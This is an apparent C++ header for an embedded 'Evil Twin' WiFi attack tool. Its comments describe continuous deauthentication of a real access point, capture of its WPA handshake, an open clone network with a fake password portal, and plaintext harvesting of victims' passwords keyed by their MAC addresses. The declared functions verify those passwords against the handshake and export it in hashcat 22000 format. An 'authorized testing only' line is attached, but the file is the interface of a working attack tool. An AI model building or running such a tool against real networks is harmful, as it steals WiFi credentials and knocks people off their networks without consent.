// Evil Twin mode: one-button coordinated attack.
// Phases: CAPTURE (aggressive deauth + sniff the REAL AP's 4-way handshake; runs
// up to 10 min but ENDS the instant the handshake is captured) -> TWIN (raise an
// OPEN clone with the same SSID + captive portal AND keep hitting the real AP
// with strong, continuous deauth so it stays unusable and only the clone works;
// the victim's phone auto-opens a native-looking "enter Wi-Fi password" sheet and
// the typed password is captured in PLAINTEXT) -> FINISH. The captured real-AP
// handshake is the oracle that proves a typed/guessed password is the network's
// real one. The operator reaches /panel by joining the open clone. The deauth
// never stops on its own; it runs until etStop(). For authorized testing only.
#pragma once
#include <Arduino.h>
#include "wpa_verify.h"

enum EtPhase { ET_IDLE, ET_CAPTURE, ET_TWIN, ET_FINISH };

// Begin targeting an AP. Validates bssid/channel; sets state to CAPTURE.
// Does NOT touch the radio itself — etTick() drives the hardware.
bool    etStart(const String& bssid, const String& ssid, uint8_t ch);
void    etStop();
void    etTick();                 // phase/radio state machine (hardware)
EtPhase etPhase();

// Record a password the victim typed into the captive portal, in PLAINTEXT
// (deduplicated by the victim's MAC). If the real-AP handshake has been
// captured, the password is immediately verified against it (correct/wrong),
// otherwise it is stored as captured-but-unverified.
void    etHarvest(const String& mac, const String& pass);

// Store the REAL target AP's captured 4-way handshake as the verification
// oracle; re-checks any already-harvested passwords against it. Called by
// etTick when a handshake completes.
void    etOnHandshake(const Handshake& hs);

// Verify an operator-supplied candidate against the captured handshake oracle,
// marking any harvested row whose password matches. Returns how many rows are
// now correct. VERIFY works only once a handshake has been captured.
int     etVerify(const String& candidate);
bool    etHasHandshake();         // true once the real-AP handshake oracle exists

String  etStatusJson();
String  etEvidenceJson();
size_t  etEvidenceCsv(char* out, size_t cap);         // CSV-escaped
size_t  etEvidenceHc22000(uint8_t* out, size_t cap);  // hashcat 22000 (the oracle)
void    etEvidenceClear();

#ifdef PIO_UNIT_TESTING
void etSetPhaseForTest(EtPhase p);   // position the machine without the radio
#endif
